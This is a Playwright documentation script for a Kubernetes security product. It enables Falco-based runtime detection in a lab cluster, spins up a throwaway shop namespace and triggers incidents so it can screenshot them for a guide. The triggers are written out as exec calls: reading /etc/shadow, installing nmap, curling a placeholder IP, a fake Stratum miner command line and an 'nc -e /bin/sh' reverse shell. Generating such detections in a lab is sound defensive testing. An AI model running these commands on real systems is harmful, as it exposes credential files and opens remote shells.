// Runtime detection tour: turns runtime detection on for the kind lab's agent, runs a small shop whose
// pods misbehave the way docs/runtime-security.md describes, and saves the screenshots of that guide. Then
// it deletes the shop and turns runtime detection off again.
//
//   E2E_RUN='^TestM1EnrollInventoryDiscovery$' ./test/e2e/run.sh   # a freshly reset lab, the agent enrolled
//   cd web && pnpm runtime-tour                                     # writes ../docs/images/runtime-*.png
//
// Needs Google Chrome (or CHROME=/path/to/chrome) and the lab kubeconfig (test/e2e/.work/kubeconfig,
// KUBECONFIG to override). Lab values only: the one password in a command line is redacted by the agent.
import { execFileSync } from 'node:child_process';
import { mkdirSync } from 'node:fs';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { chromium } from 'playwright-core';

const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..', '..');
const URL = process.env.OLYMPOS_URL ?? 'http://127.0.0.1:28080';
const OUT = process.env.OUT ?? join(ROOT, 'docs', 'images');
const KUBECONFIG = process.env.KUBECONFIG ? resolve(process.env.KUBECONFIG) : join(ROOT, 'test', 'e2e', '.work', 'kubeconfig');
const DEV_LOGIN = `${URL}/auth/dev-login?oid=00000000-0000-0000-0000-00000000ad01&name=Lab%20Admin`;
const NS = 'shop';
const run = (cmd, args) => execFileSync(cmd, args, { cwd: ROOT, env: { ...process.env, KUBECONFIG }, encoding: 'utf8' });
const quiet = (cmd, args) => {
  try {
    return run(cmd, args);
  } catch {
    return '';
  }
};
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// runtime.controlPlane: the guide's sensors page shows both kind nodes, the control-plane node too.
function agent(enabled) {
  run('helm', ['upgrade', 'olympos-agent', 'deploy/helm/olympos-agent', '-n', 'olympos-system', '--reuse-values', '--set', `runtime.enabled=${enabled}`, '--set', `runtime.controlPlane=${enabled}`, '--wait', '--timeout', '4m']);
}

async function until(what, minutes, check) {
  for (const end = Date.now() + minutes * 60_000; Date.now() < end; await sleep(3000)) {
    if (await check()) return;
  }
  throw new Error(`gave up after ${minutes} min waiting for ${what}`);
}

async function shot(page, name, target) {
  await page.waitForLoadState('networkidle', { timeout: 5000 }).catch(() => {});
  await page.waitForTimeout(500);
  await (target ?? page).screenshot({ path: join(OUT, `${name}.png`), animations: 'disabled' });
  console.log(`  ${name}.png`);
}

mkdirSync(OUT, { recursive: true });
const browser = await chromium.launch(process.env.CHROME ? { executablePath: process.env.CHROME } : { channel: 'chrome' });
const ctx = await browser.newContext({ viewport: { width: 1440, height: 900 }, colorScheme: 'dark', timezoneId: 'UTC', locale: 'en-US' });
const page = await ctx.newPage();
const api = async (path) => (await page.request.get(`${URL}/api/v1${path}`)).json();
try {
  await page.goto(DEV_LOGIN);

  // Before: the Runtime tab of a cluster without runtime detection.
  await page.goto(`${URL}/security?tab=runtime`);
  await page.getByText('Runtime detection is not enabled').waitFor();
  await shot(page, 'runtime-05-not-enabled');

  console.log('turning runtime detection on');
  agent(true);
  run('kubectl', ['-n', 'olympos-runtime', 'rollout', 'status', 'ds/olympos-falco', '--timeout=4m']);
  await until('both sensors running', 4, async () => {
    const { sensors } = await api('/security/runtime/sensors');
    return sensors?.length >= 2 && sensors.every((s) => s.state === 'running');
  });

  console.log('starting the shop');
  quiet('kubectl', ['delete', 'namespace', NS, '--wait=true']);
  run('kubectl', ['create', 'namespace', NS]);
  for (const [name, image, ...cmd] of [
    ['web', 'alpine:3.22', 'sleep', 'infinity'],
    ['checkout', 'busybox:1.37', 'sleep', 'infinity'],
    ['cache', 'busybox:1.37', 'sh', '-c', 'while true; do nc -l -p 6380; done'],
    ['feed-sync', 'curlimages/curl:8.17.0', 'sleep', 'infinity'],
  ]) {
    run('kubectl', ['-n', NS, 'create', 'deployment', name, `--image=${image}`, '--', ...cmd]);
  }
  run('kubectl', ['-n', NS, 'wait', '--for=condition=Available', 'deployment', '--all', '--timeout=3m']);
  const pod = (app) => run('kubectl', ['-n', NS, 'get', 'pod', '-l', `app=${app}`, '-o', 'jsonpath={.items[0].metadata.name}']).trim();
  const cacheIP = run('kubectl', ['-n', NS, 'get', 'pod', pod('cache'), '-o', 'jsonpath={.status.podIP}']).trim();
  const exec = (app, ...cmd) => quiet('kubectl', ['-n', NS, 'exec', pod(app), '--', ...cmd]);
  exec('web', 'cat', '/etc/shadow');
  exec('web', 'apk', 'add', '--no-network', 'nmap');
  exec('feed-sync', 'curl', '-s', '-m', '2', 'http://203.0.113.50:3333/');
  exec('checkout', 'sh', '-c', 'true stratum+tcp://pool.example:3333 --user wallet.lab --pass lab-pool-password');
  for (let i = 0; i < 3; i++) exec('checkout', 'timeout', '2', 'nc', cacheIP, '6380', '-e', '/bin/sh');
  await until('five incidents', 3, async () => (await api(`/security/runtime/incidents?state=active&q=`)).incidents?.length >= 5);
  await sleep(8000);

  // The incidents.
  await page.goto(`${URL}/security?tab=runtime`);
  await page.getByRole('heading', { name: 'Runtime incidents' }).waitFor();
  await shot(page, 'runtime-01-incidents');

  // A miner: the pool password is removed in the cluster.
  const { incidents } = await api('/security/runtime/incidents?state=active');
  const miner = incidents.find((i) => i.rule === 'Detect crypto miners using the Stratum protocol');
  await page.goto(`${URL}/security/runtime/incidents/${miner.id}`);
  await page.getByRole('heading', { name: 'Process tree' }).waitFor();
  await shot(page, 'runtime-02-incident');

  // Sensors and exceptions.
  await page.goto(`${URL}/security/runtime/sensors`);
  await page.getByRole('heading', { name: 'Clusters' }).waitFor();
  await shot(page, 'runtime-03-sensors');

  // An exception from the /etc/shadow incident, filled in and not saved.
  const shadow = incidents.find((i) => i.rule === 'Read sensitive file untrusted');
  await page.goto(`${URL}/security/runtime/incidents/${shadow.id}`);
  await page.getByRole('button', { name: 'Create exception' }).click();
  const dialog = page.getByRole('dialog');
  await dialog.getByLabel('Process path (optional)').fill('/bin/cat');
  await dialog.getByLabel('Reason').fill('The web image checks its own users at start (ticket OPS-412).');
  await shot(page, 'runtime-04-exception', dialog);
  await dialog.getByRole('button', { name: 'Cancel' }).click();
} finally {
  await browser.close();
  console.log('deleting the shop and turning runtime detection off');
  quiet('kubectl', ['delete', 'namespace', NS, '--wait=false']);
  if (!process.env.KEEP_RUNTIME) agent(false);
}
